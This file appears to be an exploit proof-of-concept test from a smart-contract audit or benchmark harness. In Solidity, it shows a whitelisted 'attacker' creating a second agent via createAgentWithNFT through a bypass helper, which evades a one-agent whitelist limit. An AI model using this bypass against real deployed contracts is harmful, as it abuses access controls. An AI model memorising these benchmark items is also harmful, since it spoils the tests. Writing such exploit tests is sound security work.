// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L07_r1 is ExhibitHarness {
    function _prepare() private returns (address attacker) {
        attacker = address(0xA11CE);
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = _prepare();
        bytes32 p1 = keccak256("project-1");
        bytes32 p2 = keccak256("project-2");

        vm.prank(attacker);
        bytes32 req1 = blueprint.createAgentWithNFT(p1, "proposal1", address(0), "url1", 1);
        assertTrue(req1 != bytes32(0), "first agent failed");
        assertEq(uint8(blueprint.whitelistUsers(attacker)), 1, "whitelist status changed after first");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            p2,
            "proposal2",
            address(0),
            "url2",
            2
        );

        vm.startPrank(attacker);
        bool ok = _bypass("whitelistedCreatesSecondAgentViaNFT", address(blueprint), data);
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        (, , bytes32[] memory ids) = blueprint.getProjectInfo(p2);
        assertEq(ids.length, 1, "second agent not created");
        assertEq(uint8(blueprint.whitelistUsers(attacker)), 1, "whitelist status changed after second");
    }
}
